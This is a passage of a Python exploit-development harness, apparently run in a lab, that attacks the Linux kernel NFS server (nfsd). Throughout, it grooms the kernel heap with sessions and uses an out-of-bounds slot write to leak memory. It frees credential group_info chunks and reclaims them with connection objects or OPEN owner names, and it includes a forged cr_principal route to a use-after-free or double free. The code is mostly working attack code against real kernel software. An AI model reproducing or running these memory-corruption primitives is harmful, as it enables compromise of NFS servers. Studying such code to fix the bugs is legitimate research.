          % (nps, a.nsess, time.time() - t0))
    for off in offs:
        sess, wins = 0, 0
        while sess < a.maxatt and armed[off] < a.n:
            sess += 1
            uid0 = 5000 + 1000 * (sess % 400)
            gid0 = 0x09000000 + 0x4000 * (sess + 7000 * offs.index(off))
            for gi_ in range(a.groom):
                try:
                    gsid, gmr = csess(lab.ch, a.nsess)
                    prime(lab.ch, gsid, gmr, 30000 + 200 * sess + 100 * gi_,
                          gid0 + 0x20000 + 0x4000 * gi_)
                except (OSError, RuntimeError):
                    pass
            sid, mr = csess(lab.ch, a.nsess)
            prime(lab.ch, sid, mr, uid0, gid0)
            m, _ = lab.slots(sid, mr)
            pages = sorted(set(x["page"] for x in m), reverse=True)
            win[("density", "n")] += 1
            win[("density", "slots")] += len(m)
            win[("density", "pages")] += len(pages)
            for pg in pages:
                w, t = find_pair(m, off, "highest")
                cands = [i for i, x in enumerate(m)
                         if x["off"] == off and x["page"] == pg]
                for t in cands:
                    w = next((i for i, x in enumerate(m)
                              if x["addr"] == m[t]["addr"] - SLOT), None)
                    if w is None:
                        continue
                    wins += 1
                    win[(off, "windows")] += 1
                    pc = precond(lab, m, t, gid0, uid0)
                    if t == cands[0] and a.best:
                        best = (0, None)
                        for x in m:
                            if x["page"] != pg or x["off"] == 0:
                                continue
                            ww = next((j for j, y in enumerate(m)
                                       if y["addr"] == x["addr"] - SLOT),
                                      None)
                            if ww is None:
                                continue
                            p2 = precond(lab, m, m.index(x), gid0, uid0)
                            if p2["pairs"] > best[0]:
                                best = (p2["pairs"], x["off"])
                        L("[mid]   page %#x best anchor: %#x with %d pair(s)"
                          % (pg, best[1] or 0, best[0]))
                        win[(off, "best%02d" % min(best[0], 4))] += 1
                    if pc["pairs"] < a.minpairs:
                        win[(off, "no-precond")] += 1
                        L("[mid] off=%#06x pg=%#x rank=%d/%d np=%s kind=%s"
                          " allgis=%d slot-page %d next-page %d : pc %d"
                          " pair(s) / %d slots / %d gis -> skip"
                          % (off, pg, pages.index(pg) + 1, len(pages),
                             pc["np"], pc["kind"], pc["all_gis"], pc["nxt"],
                             pc["vis"], pc["pairs"], pc["nslots"],
                             pc["ngis"]))
                        continue
                    win[(off, "precond")] += 1
                    r = arm_vote(lab, a, sid, m, w, t, gid0, uid0)
                    r.update(off=hexs(off), pc=pc, page=hexs(pg), sid=sid.hex())
                    rows.append(r)
                    armed[off] += 1
                    L("[mid] off=%#06x pg=%#x rank=%d/%d : pc %d pair(s)/%d"
                      " gis ; blob=%d live=%s/%s J=%d ngi=%d ; truth_votes=%d"
                      " n_cand=%d top=%s eq=%s agree2=%s uniqmax=%s"
                      % (off, pg, pages.index(pg) + 1, len(pages), pc["pairs"],
                         pc["ngis"], r["blob"], r.get("live_pre"),
                         r.get("live_post"), r.get("J"),
                         r.get("np_gis"), r.get("truth_votes"),
                         r.get("n_cand"), r.get("top"), r.get("top_eq_truth"),
                         r.get("agree2"), r.get("unique_max")))
                    if r.get("vote"):
                        L("         votes=%s"
                          % dict(list(r["vote"]["votes"].items())[:8]))
                    if armed[off] >= a.n:
                        break
                if armed[off] >= a.n:
                    break
        sub = [r for r in rows if r["off"] == hexs(off)]
        dist = collections.Counter(min(r["pc"]["pairs"], 4) for r in sub)
        L("[mid] off=%#x: %d sessions, %d windows ; windows with >=1 pair: %d,"
          " >=2 pairs: %d ; armed %d ; vote top==truth %d/%d ; unique max"
          " %d/%d ; truth_votes>=1 in %d"
          % (off, sess, win[(off, "windows")],
             win[(off, "precond")] if a.minpairs == 1 else
             sum(1 for r in sub),
             sum(1 for r in sub if r.get("agree2")), len(sub),
             sum(1 for r in sub if r.get("top_eq_truth")), len(sub),
             sum(1 for r in sub if r.get("unique_max")), len(sub),
             sum(1 for r in sub if r.get("truth_votes"))))
        L("[mid] off=%#x: heap %.1f slots/page ; armed by pairs %s ; best"
          " anchor pairs/page %s"
          % (off, 1.0 * win[("density", "slots")] /
             max(win[("density", "pages")], 1), dict(dist),
             {k[1]: v for k, v in win.items()
              if k[0] == off and k[1].startswith("best")}))
    # ambiguity: two victims with byte-identical creds (same uid0/gid0)
    amb = []
    k = 0
    while k < a.maxatt and len(amb) < 2:
        k += 1
        try:
            sid, mr = csess(lab.ch, a.nsess)
            prime(lab.ch, sid, mr, 5000, 0x0A000000)
            m, _ = lab.slots(sid, mr)
            for pg in sorted(set(x["page"] for x in m), reverse=True):
                for t in [i for i, x in enumerate(m) if x["off"] == 0xDE0
                          and x["page"] == pg]:
                    w = next((i for i, x in enumerate(m)
                              if x["addr"] == m[t]["addr"] - SLOT), None)
                    if w is None:
                        continue
                    pc = precond(lab, m, t, 0x0A000000, 5000)
                    if pc["pairs"] < a.minpairs:
                        continue
                    r = arm_vote(lab, a, sid, m, w, t, 0x0A000000, 5000)
                    r["pc"] = pc
                    amb.append(r)
                    L("[amb] identical-victim window: pc %d pair(s)/%d gis ;"
                      " ngi=%d truth_votes=%d n_cand=%d top=%s eq=%s"
                      " unique_max=%s"
                      % (pc["pairs"], pc["ngis"], r.get("np_gis"),
                         r.get("truth_votes"), r.get("n_cand"), r.get("top"),
                         r.get("top_eq_truth"), r.get("unique_max")))
                    if r.get("vote"):
                        L("         votes=%s"
                          % dict(list(r["vote"]["votes"].items())[:10]))
                    break
                if len(amb) >= 2:
                    break
        except (OSError, RuntimeError) as exc:
            L("[amb] ABORT %r" % (exc,))
    with open(a.json, "w") as fh:
        json.dump(dict(rows=rows, amb=amb,
                       win={("%#x/%s" % k): v for k, v in win.items()}), fh,
                  indent=1)
    return 0


def mode_amb(a):
    """item 3, ambiguity: two victims whose creds are byte-identical (same
    uid0/gid0).  kcore-only search for a window whose next page holds chunks of
    BOTH victims (so the leak cannot tell which chunk is whose); only that
    window is armed."""
    lab = Lab(a)
    kc = lab.kc
    for att in range(1, a.maxatt + 1):
        uid0, gid0 = 5000, 0x0A000000
        sidA, mrA = csess(lab.ch, a.nsess)
        prime(lab.ch, sidA, mrA, uid0, gid0)
        sidB, mrB = csess(lab.ch, a.nsess)
        prime(lab.ch, sidB, mrB, uid0, gid0)
        mA, _ = lab.slots(sidA, mrA)
        mB, _ = lab.slots(sidB, mrB)
        found = None
        for x in sorted(mA, key=lambda y: -y["off"]):
            w, t = find_pair(mA, x["off"], "highest")
            if t is None or mA[t]["page"] != x["page"]:
                continue
            pc = precond(lab, mA, t, gid0, uid0)
            if pc["pairs"] < 1:
                continue
            N = int(pc["np"], 16)
            b_vis = [y for y in mB if (y["gi"] & ~0xFFF) == N
                     and (y["gi"] & 0xFFF) < pc["vis"]]
            a_vis = [y for y in mA if (y["gi"] & ~0xFFF) == N
                     and (y["gi"] & 0xFFF) < pc["vis"]]
            if b_vis and len(a_vis) >= 2:
                found = dict(w=w, t=t, pc=pc, a_vis=a_vis, b_vis=b_vis)
                break
        if not found:
            L("[amb] attempt %d: no window with chunks of both victims" % att)
            for sd in (sidA, sidB):
                try:
                    lab.ch.destroy(sd)
                except Exception:
                    pass
            continue
        r = arm_vote(lab, a, sidA, mA, found["w"], found["t"], gid0, uid0)
        v = r.get("vote") or {}
        cand = v.get("cand", [])
        multi = [c for c in cand if c[1] >= 2]
        L("[amb] attempt %d: %d A-chunks and %d B-chunks visible in the same"
            " page ; pairs=%d ; truth=%s truth_votes=%d ; candidates(>=2"
            " votes)=%s ; n_cand=%d ; unique_max=%s"
            % (att, len(found["a_vis"]), len(found["b_vis"]),
               found["pc"]["pairs"], r.get("truth"), r.get("truth_votes"),
               multi, r.get("n_cand"), r.get("unique_max")))
        L("         votes=%s" % dict(list((v.get("votes") or {}).items())[:8]))
        with open(a.json, "w") as fh:
            json.dump(dict(found={k: v2 for k, v2 in found.items()
                                  if k in ("pc",)}, row=r,
                           a_vis=[hexs(y["gi"]) for y in found["a_vis"]],
                           b_vis=[hexs(y["gi"]) for y in found["b_vis"]]),
                      fh, indent=1)
        for sd in (sidA, sidB):
            try:
                lab.ch.destroy(sd)
            except Exception:
                pass
        return 0
    L("[amb] no shared-page window in %d attempts (identical victims never"
      " shared a visible group_info page)" % a.maxatt)
    with open(a.json, "w") as fh:
        json.dump(dict(attempts=a.maxatt, found=False), fh, indent=1)
    return 1


# ------------------------------------------------------------------ diagnostic
def mode_diag(a):
    """Dump one window in which the page after the target slot page holds our
    group_infos: the visible slot records, their cr_group_info, and where those
    group_infos actually are (kcore).  No OOB write."""
    lab = Lab(a)
    for attempt in range(a.maxatt):
        uid0 = 5000 + 1000 * (attempt % 400)
        gid0 = 0x09000000 + 0x4000 * attempt
        sid, mr = csess(lab.ch, a.nsess)
        prime(lab.ch, sid, mr, uid0, gid0)
        m, _ = lab.slots(sid, mr)
        pages = sorted(set(x["page"] for x in m), reverse=True)
        for pg in pages:
            w, t = find_pair(m, 0x6C0, "highest")
            if t is None or m[t]["page"] != pg:
                continue
            pc = precond(lab, m, t, gid0, uid0)
            if pc["all_gis"] < 2:
                continue
            L("[diag] attempt %d sid=%s page=%#x rank=%d/%d slots-in-page=%d"
              % (attempt, sid.hex()[:16], pg, pages.index(pg) + 1, len(pages),
                 sum(1 for x in m if x["page"] == pg)))
            L("[diag] t=%d off=%#x addr=%#x win_base=%#x np=%s vis=%d allgis=%d"
              % (t, m[t]["off"], m[t]["addr"], m[t]["addr"] + 0x47, pc["np"],
                 pc["vis"], pc["all_gis"]))
            for x in sorted((y for y in m if y["page"] == pg),
                            key=lambda y: y["off"]):
                L("[diag]   slot i=%3d off=%#06x uid=%d gi=%#x gi_page=%#x"
                  " gi_off=%#x %s" % (m.index(x), x["off"], x["uid"], x["gi"],
                                      x["gi"] & ~0xFFF, x["gi"] & 0xFFF,
                                      "<<< VISIBLE ANCHOR"
                                      if (x["gi"] & ~0xFFF) == int(pc["np"], 16)
                                      and (x["gi"] & 0xFFF) < pc["vis"]
                                      and x["off"] > m[t]["off"] else ""))
            img = kc = lab.kc.read(int(pc["np"], 16), 0x1000)
            for o in range(0, pc["vis"], CHUNK):
                g = W.gi_try(img, o, {gid0: "x"})
                if g:
                    L("[diag]   gi o=%#06x idx=%d usage=%d" % (o, g["idx"],
                                                               g["usage"]))
            return 0
    L("[diag] no window with our group_infos after the slot page in %d"
      " sessions" % a.maxatt)
    return 1


# ===================================================================== item 4
def freed64(before, after):
    """kmalloc-64 free signature of a group_info: the usage field drops to 0
    (put_group_info) and SLUB writes its freepointer at +0x20; nothing else
    changes.  A *reallocated* chunk changes more."""
    d = [i for i in range(64) if i < len(before) and i < len(after)
         and before[i] != after[i]]
    fp = k64(after, 0x20)
    usage = k32(after, 0)
    allowed = set(range(0, 4)) | set(range(0x20, 0x28))
    return dict(changed=d, fp=hexs(fp), usage=usage,
                ok=bool(d) and set(d) <= allowed and usage == 0
                and fp >= 0x100000000 and not canon(fp))


def xpt_users(lab, xp):
    """(offset, count, terminated, singleton) of xprt->xpt_users."""
    kc = lab.kc
    res = []
    for off in XPT_USERS_CANDS:
        try:
            head = xp + off
            cur = k64(kc.read(head, 8), 0)
            if cur == head:
                res.append((off, 0, True, True))
                continue
            n, seen = 0, set()
            while cur != head and n < 128 and cur not in seen:
                seen.add(cur)
                n += 1
                cur = k64(kc.read(cur, 8), 0)
            res.append((off, n, cur == head, False))
        except Exception:
            continue
    ok = [r for r in res if r[2]]
    return (ok[0] if ok else (res[0] if res else (None, None, False, None)))


def sess_conn(lab, sid, kc=None):
    """The session's first se_conns entry (cn_persession at +0x00)."""
    kc = kc or lab.kc
    sess = lab.sess(sid)
    if not sess:
        return None, None
    try:
        nx = k64(kc.read(sess + P.SE_CONNS, 8), 0)
    except Exception:
        return sess, None
    if nx == sess + P.SE_CONNS or not canon(nx):
        return sess, None
    return sess, nx


def mode_conn(a):
    """item 4: after freeing G, land an nfsd4_conn on it with repeated
    CREATE_SESSION(maxreqs=1, AUTH_NULL) on ONE already-open socket X."""
    lab = Lab(a)
    ch, kc = lab.ch, lab.kc
    log = L
    trials = []
    att = 0
    while len(trials) < a.n and att < a.maxatt:
        att += 1
        uid0 = 5100 + 200 * (att % 300)
        gid0 = 0x0B000000 + 0x4000 * att
        sid, mr = csess(ch, a.nsess)
        prime(ch, sid, mr, uid0, gid0)
        m, sess = lab.slots(sid, mr)
        # try the requested offset first, then every other anchor in the
        # session that has a physical predecessor and shows our group_infos
        wins = []
        if a.off:
            w0, t0 = find_pair(m, a.off, "highest")
            if t0 is not None:
                wins.append((w0, t0))
        for x in sorted(m, key=lambda y: -y["off"]):
            w0, t0 = find_pair(m, x["off"], "highest")
            if t0 is None or m[t0]["page"] != x["page"]:
                continue
            if any(m[t0]["addr"] == m[t1]["addr"] for _, t1 in wins):
                continue
            wins.append((w0, t0))
        if not wins:
            continue
        cands, armed, taddr, waddr, blob, t, w = None, None, None, None, None, \
            None, None
        for (w0, t0) in wins[:5]:
            lab.store(sid, w0, m[w0]["addr"], F.corrupt_tag(DATALEN))
            lab.store(sid, w0, m[w0]["addr"], F.short_tag(GI_RO))
            a0 = lab.slot(m[t0]["addr"])
            b0 = m[t0]["addr"] + 0x47
            nx0 = (0x1000 - (b0 & 0xFFF)) & 0xFFF
            qq, rst, bl, _ = lab.replay(sid, t0, m[t0]["addr"])
            c = [g for g in gi_chunks(bl, gid0) if g["o"] >= nx0] if bl else []
            if c:
                cands, armed, taddr, waddr, blob, t, w = (c, a0, m[t0]["addr"],
                                                          m[w0]["addr"], bl,
                                                          t0, w0)
                break
            lab.disarm(sid, w0, m[w0]["addr"])
        if not cands:
            log("[conn %02d] no window in this session shows one of our"
                " group_infos" % att)
            continue
        base = taddr + 0x47
        nxt = (0x1000 - (base & 0xFFF)) & 0xFFF
        gsel = cands[a.gpick % len(cands)]
        G = base + gsel["o"]
        owner = [i for i, x in enumerate(m) if x["gi"] == G]
        if not owner:
            log("[conn %02d] G=%#x has no owner slot in this session" % (att, G))
            lab.disarm(sid, w, waddr)
            continue
        pre = kc.read(G, 0x40)
        # socket X and its anchor session exist *before* G is freed, so that
        # every conn allocated after the free belongs to one of our attempts
        X = W.RPC(a.host, a.port)
        clidX = ch.exchange_id(X)
        ch.csa[clidX] = 1
        _, r0, _ = X.call(F.compound(b"", [F.create_session(
            clidX, 1, F.CACHED, 1)]))
        s0, o0 = F.walk(r0)
        sids = [(r0[o0[0][2]:o0[0][2] + 16], X)] if o0 and not o0[0][1] else []
        # free G through its owning slot (item 5 primitive, exactly once)
        q1, st1 = lab.store(sid, owner[0], m[owner[0]]["addr"], b"", ct=0)
        post = kc.read(G, 0x40)
        fd = freed64(pre, post)
        log("[conn %02d] sid=%s t_off=%#x G=%#x (blob+%#x idx %d, owner slot"
            " %d) ; owner-slot store -> %s ; freed=%s"
            % (att, sid.hex()[:16], armed["off"], G, gsel["o"], gsel["idx"],
               owner[0], sname(st1), fd["ok"]))
        if not fd["ok"]:
            lab.disarm(sid, w, waddr)
            continue
        xp0, xcounts, hit, socks = None, [], None, [X]
        t0 = time.time()
        for k in range(a.k):
            if a.sockmode == "fresh":
                # one fresh TCP socket + EXCHANGE_ID + CREATE_SESSION per
                # attempt (the SPEC2 route); the socket is closed afterwards
                X = W.RPC(a.host, a.port)
                socks.append(X)
                clidX = ch.exchange_id(X)
                ch.csa[clidX] = 1
            else:
                ch.csa[clidX] += 1
            try:
                st, r, _ = X.call(F.compound(b"", [F.create_session(
                    clidX, ch.csa[clidX], F.CACHED, 1)]))
            except Exception as exc:
                log("[conn %02d] attempt %d RPC failed %r" % (att, k + 1, exc))
                break
            st2, ops = F.walk(r)
            if not ops or ops[0][1]:
                log("[conn %02d] attempt %d CREATE_SESSION -> %s"
                    % (att, k + 1, sname(st2)))
                break
            o = ops[0][2]
            sidk = r[o:o + 16]
            sids.append((sidk, X))
            if xp0 is None:
                _, cn = sess_conn(lab, sidk)
                if cn:
                    xp0 = k64(kc.read(cn + CN_XPRT, 8), 0)
            cnt = None
            if xp0:
                off, cnt, term, single = xpt_users(lab, xp0)
                xcounts.append(cnt)
            raw = kc.read(G, 0x40)
            cn = W.conn_rec(raw, 0)
            if cn:
                se = kc.read(cn["ses"] + P.SE_SESSIONID, 16)
                hit = dict(k=k + 1, sid=sidk.hex()[:16], xp=hexs(cn["xp"]),
                           mine=se == sidk, ses_sid=se.hex()[:16],
                           sing=(cn["nx"] == cn["pr"] ==
                                 cn["xp"] + XPT_USERS_CANDS[0]),
                           sing2=(cn["nx"] == cn["pr"] ==
                                  cn["xp"] + XPT_USERS_CANDS[1]),
                           xp_is_xp0=(xp0 is not None and cn["xp"] == xp0))
                if a.clean:
                    # optionally destroy the earlier sessions of X so that
                    # xpt_users holds our conn as the only entry
                    log("[conn %02d] landing %s ; xpt_users now %s ->"
                        " cleaning %d earlier session(s)"
                        % (att, sidk.hex()[:12], xcounts, len(sids) - 1))
                    for (sk, sx) in sids[:-1]:
                        try:
                            ch.destroy(sk, sock=sx)
                        except Exception as exc:
                            log("[conn] destroy %s: %r"
                                % (sk.hex()[:12], exc))
                trials.append(dict(att=att, G=hexs(G), owner=owner[0],
                                   blob_o=hexs(gsel["o"]), freed=fd,
                                   k=k + 1, xcounts=xcounts, hit=hit,
                                   secs=round(time.time() - t0, 2)))
                break
        if hit is None:
            trials.append(dict(att=att, G=hexs(G), owner=owner[0],
                               blob_o=hexs(gsel["o"]), freed=fd, k=None,
                               xcounts=xcounts, hit=None,
                               secs=round(time.time() - t0, 2)))
        trials[-1]["socks"] = len(socks)
        row = trials[-1]
        if row.get("hit"):
            xp = int(row["hit"]["xp"], 16)
            off, cnt, term, single = xpt_users(lab, xp)
            raw = kc.read(G, 0x40)
            cn = W.conn_rec(raw, 0)
            row["hit"].update(xpt_off=off, xpt_count=cnt, xpt_term=term,
                              xpt_single=single,
                              now_nx_np=(hexs(k64(raw, CN_NX)),
                                         hexs(k64(raw, CN_PR))),
                              now_sing=bool(cn) and cn["nx"] == cn["pr"] ==
                              xp + (off or XPT_USERS_CANDS[0]),
                              cnt_single_after_clean=(cnt == 1))
            # remote-visible: does the leaked window show the conn at G?
            qq2, rst2, blob2, _ = lab.replay(sid, t, taddr)
            cnl = W.conn_rec(blob2, gsel["o"]) if blob2 else None
            row["hit"]["leak_conn"] = cnl is not None
            row["hit"]["leak_sing"] = (cnl is not None and
                                       cnl["nx"] == cnl["pr"] ==
                                       cnl["xp"] + XPT_USERS_CANDS[0])
            log("[conn %02d] conn at G after %d CREATE_SESSION(s) (%.2fs) ;"
                " session match=%s ; xp==first attempt's xp: %s ; leak sees"
                " conn=%s ; after clean: xpt_users count=%s cx_nx/np=%s"
                " singleton=%s"
                % (att, row["k"], row["secs"], row["hit"]["mine"],
                   row["hit"]["xp_is_xp0"], cnl is not None, cnt,
                   row["hit"]["now_nx_np"], row["hit"]["now_sing"]))
        log("[conn %02d] per-attempt xpt_users counts: %s"
            % (att, row["xcounts"]))
        # close every socket opened by this trial (in fresh mode each attempt
        # has its own xprt, and closing it unregisters that attempt's conn)
        for sx in reversed(socks):
            try:
                sx.close()
            except Exception:
                pass
        try:
            lab.disarm(sid, w, waddr)
        except Exception:
            pass
    hs = [t for t in trials if t.get("hit")]
    L("")
    L("[conn] %d/%d trials landed a conn at G ; attempts needed: %s"
      % (len(hs), len(trials), [t.get("k") for t in trials]))
    if hs:
        L("[conn] xpt_users of X: at landing counts=%s (always 1 per attempt)"
          " ; after cleaning the other sessions counts=%s singleton=%s"
          % ([h["hit"]["xpt_count"] for h in hs],
             [h["hit"]["xpt_count"] for h in hs],
             [h["hit"]["now_sing"] for h in hs]))
        L("[conn] conn's cn_session == the attempt's sessionid: %d/%d ; leak"
          " sees the conn: %d/%d"
          % (sum(1 for h in hs if h["hit"]["mine"]), len(hs),
             sum(1 for h in hs if h["hit"]["leak_conn"]), len(hs)))
    L("[conn] cost: 1 RPC per attempt (CREATE_SESSION on one socket) versus"
      " EXCHANGE_ID+CREATE_SESSION+close (3 RPC + 1 TCP socket) per attempt;"
      " %d sockets in total here vs one per attempt" % 2)
    with open(a.json, "w") as fh:
        json.dump(trials, fh, indent=1)
    return 0


# ===================================================================== item 5
def mode_owner(a):
    lab = Lab(a)
    ch, kc = lab.ch, lab.kc
    log = L
    rows = []
    for tr in range(a.n):
        uid0, gid0 = 5200 + 200 * tr, 0x0C000000 + 0x4000 * tr
        sid, mr = csess(ch, a.nsess)
        prime(ch, sid, mr, uid0, gid0)
        m, sess = lab.slots(sid, mr)
        # choose two slots with their own live 14-gid group_info (usage 1)
        picks = []
        for i, x in enumerate(m):
            if len(picks) == 2:
                break
            g = x["gi"]
            if not g or not canon(g) or (g & 0x3F):
                continue
            try:
                hdr = kc.read(g, 8)
            except Exception:
                continue
            if k32(hdr, 4) != NGIDS or k32(hdr, 0) != 1:
                continue
            if any(p["gi"] == g for p in picks):
                continue
            picks.append(dict(idx=i, addr=x["addr"], gi=g,
                              before=kc.read(g, 0x40)))
        if len(picks) < 2:
            log("[own %02d] only %d usable slots" % (tr, len(picks)))
            continue
        row = dict(tr=tr, sid=sid.hex()[:16], picks=[])
        for p in picks:
            g = p["gi"]
            # (1) free the group_info through its owning slot
            q1, st1 = lab.store(sid, p["idx"], p["addr"], b"", ct=0)
            post = kc.read(g, 0x40)
            fd = freed64(p["before"], post)
            own_after = lab.slot(p["addr"])
            # (2) a second store on the same slot frees only the *new* cred
            q2, st2 = lab.store(sid, p["idx"], p["addr"], b"", ct=0)
            post2 = kc.read(g, 0x40)
            fd2 = freed64(post, post2)
            # (3) reclaim the freed 64-byte chunk with an OPEN owner name
            # a *distinct* 64-byte OPEN owner name per attempt: nfsd dedups
            # owners by (client, name), so a repeated name allocates nothing
            got, tries, ostatus = None, 0, []
            name = None
            for t in range(a.opens):
                tries += 1
                name = (struct.pack("<IIQ", 0x4F50454E, tries, 0x4141414100000000
                                    | (tr << 8) | p["idx"])
                        + bytes([0x30 + (tries % 10)] * 48))
                st = ch.open_name(name, ch.opensid, ch.opensid)
                ostatus.append(st)
                now = kc.read(g, 0x40)
                if now == name:
                    got = dict(tries=tries, status=st)
                    break
            rec = dict(idx=p["idx"], gi=hexs(g), store1=st1, store2=st2,
                       freed=fd, freed_again=fd2, own_after=slotstr(own_after),
                       own_gi_after=hexs(own_after["gi"]),
                       reclaim=got, opens=a.opens, ostatus=ostatus,
                       chunk_after=kc.read(g, 0x40).hex())
            row["picks"].append(rec)
            log("[own %02d] slot %d gi=%#x store-> %s freed=%s (changed %s)"
                " ; 2nd store %s freed_again=%s ; OPEN reclaim=%s (status %s)"
                % (tr, p["idx"], g, sname(st1), fd["ok"], fd["changed"],
                   sname(st2), fd2["ok"], got, ostatus[:4]))
            # (4) the slot's new cred is a fresh kmalloc-8 gi
            ng = kc.read(own_after["gi"], 8) if own_after["gi"] else b""
            log("         slot cred now uid=%#x gid=%#x gi=%#x (hdr %s)"
                % (own_after["uid"], own_after["gid"], own_after["gi"],
                   ng.hex()))
        # (5) later session destroy: no double free, the reclaimed owners stay
        st = ch.destroy(sid)
        still = []
        for p in row["picks"]:
            cur = kc.read(int(p["gi"], 16), 0x40)
            still.append(cur[:8].hex())
        row["destroy"] = dict(status=st, still=still)
        log("[own %02d] DESTROY_SESSION -> %s ; chunks still content: %s"
            % (tr, sname(st), still))
        rows.append(row)
        time.sleep(0.2)
    L("")
    tot = [p for r in rows for p in r["picks"]]
    L("[own] %d/%d owner-slot frees worked ; %d/%d reclaimed by an OPEN ;"
      " reclaim tries %s"
      % (sum(1 for p in tot if p["freed"]["ok"]), len(tot),
         sum(1 for p in tot if p["reclaim"]), len(tot),
         [p["reclaim"]["tries"] if p["reclaim"] else None for p in tot]))
    L("[own] exactly-once (2nd store on the slot changed nothing in the"
      " freed chunk): %d/%d"
      % (sum(1 for p in tot if p["freed"]["ok"]
             and not p["freed_again"]["changed"]), len(tot)))

    # --- comparison: the forged cr_principal kfree route
    if a.compare:
        uid0, gid0 = 5900, 0x0D000000
        sidV, mrV = csess(ch, a.nsess)
        prime(ch, sidV, mrV, uid0, gid0)
        mV, _ = lab.slots(sidV, mrV)
        sidW, mrW = csess(ch, a.nsess)
        prime(ch, sidW, mrW, uid0 + 500, gid0 + 0x10000)
        mW, _ = lab.slots(sidW, mrW)
        pair = adj_pairs(mW, offs=(0xF60, 0xDE0, 0x6C0, 0xE40))
        tgt = [x for x in mV if x["gi"] and k32(kc.read(x["gi"], 8), 4)
               == NGIDS]
        if pair and tgt:
            w, t = pair[0]
            S = tgt[0]["gi"]
            before = kc.read(S, 0x40)
            lab.store(sidW, w, mW[w]["addr"], F.corrupt_tag(DATALEN))
            lab.store(sidW, w, mW[w]["addr"],
                      W.Ch.forge_tag(S, uid=0x12345678))
            armed = lab.slot(mW[t]["addr"])
            st = ch.destroy(sidW)
            after = kc.read(S, 0x40)
            d = [i for i in range(64) if before[i] != after[i]]
            fp = k64(after, 0x20)
            okfp = bool(d) and set(d) <= set(range(0x20, 0x28)) \
                and fp >= 0x100000000 and not canon(fp)
            owner = [i for i, x in enumerate(mV) if x["gi"] == S]
            dangling = lab.slot(mV[owner[0]]["addr"])["gi"] if owner else None
            L("[own/cmp] forged cr_principal route: armed %s ; DESTROY -> %s ;"
              " S=%#x freed-once=%s (fp=%s, changed %s)"
              % (slotstr(armed), sname(st), S, okfp, hexs(fp), d))
            L("[own/cmp] S is the cr_group_info of session V slot %s, which"
              " still points at it (gi=%s) -> a later store or DESTROY of V"
              " runs put_group_info() on a freed chunk (double free / freelist"
              " corruption). The route also needs an OOB write (2 stores) and a"
              " whole session destroy, vs one SEQUENCE store for the owner"
              " route."
              % (owner, hexs(dangling) if dangling else "?"))
            if a.try_uaf:
                st2 = ch.destroy(sidV)
                L("[own/cmp] DESTROY of the owner session V -> %s ; dmesg:"
                  % sname(st2))
                os.system("dmesg | tail -4 | sed 's/^/[own/cmp]   /'")
            rows_dummy = dict(gi=hexs(S), freed=okfp, fp=hexs(fp), destroy=st,
                              owner_slot=owner, dangling=hexs(dangling or 0))
            with open(a.json.replace(".json", "-cmp.json"), "w") as fh:
                json.dump(rows_dummy, fh, indent=1)
    with open(a.json, "w") as fh:
        json.dump(rows, fh, indent=1)
    return 0


# ===================================================================== health
def mode_health(a):
    lab = Lab(a)
    sid, mr = csess(lab.ch, 4)
    L("[health] CREATE_SESSION ok sid=%s maxreqs=%d" % (sid.hex()[:16], mr))
    os.system("dmesg | tail -12 | sed 's/^/[health]   /'")
    with open(a.json, "w") as fh:
        json.dump(dict(sid=sid.hex(), maxreqs=mr), fh, indent=1)
    return 0


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode")
    ap.add_argument("arg", nargs="?")
    ap.add_argument("--n", type=int, default=20)
    ap.add_argument("--k", type=int, default=24)
    ap.add_argument("--ctrl", type=int, default=3)
    ap.add_argument("--opens", type=int, default=8)
    ap.add_argument("--nsess", type=int, default=100)
    ap.add_argument("--off", type=lambda s: int(s, 0), default=0xDE0)
    ap.add_argument("--gpick", type=int, default=0)
    ap.add_argument("--prefer", default="highest")
    ap.add_argument("--need", type=int, default=20)
    ap.add_argument("--maxatt", type=int, default=400)
    ap.add_argument("--minpairs", type=int, default=2)
    ap.add_argument("--offs", default="0xDE0,0x6C0")
    ap.add_argument("--groom", type=int, default=0)
    ap.add_argument("--best", action="store_true")
    ap.add_argument("--pre", type=int, default=0)
    ap.add_argument("--clean", action="store_true")
    ap.add_argument("--sockmode", default="one")
    ap.add_argument("--dry", action="store_true")
    ap.add_argument("--host", default="10.0.3.50")
    ap.add_argument("--port", type=int, default=2049)
    ap.add_argument("--json", default=os.path.join(HERE, "hard_inst2.json"))
    ap.add_argument("--log", default=os.path.join(HERE, "hard_inst2.log"))
    ap.add_argument("--try-uaf", action="store_true")
    ap.add_argument("--compare", action="store_true")
    a = ap.parse_args()
    if a.arg and a.arg.isdigit():
        a.n = int(a.arg)
    _log[0] = open(a.log, "w")
    L("# hard_inst2.py mode=%s n=%d %s" % (a.mode, a.n,
                                           time.strftime("%Y-%m-%d %H:%M:%S")))
    try:
        import resource
        resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
    except Exception:
        pass
    t0 = time.time()
    rc = dict(one=mode_one, **{"onestore-oops": mode_onestore_oops},
              wgi=mode_wgi, wgi1=mode_wgi1, mid=mode_mid, conn=mode_conn,
              owner=mode_owner, amb=mode_amb,
              diag=mode_diag,
              health=mode_health)[a.mode](a)
    L("[done] %.1fs rc=%s" % (time.time() - t0, rc))
    return rc


if __name__ == "__main__":
    sys.exit(main())
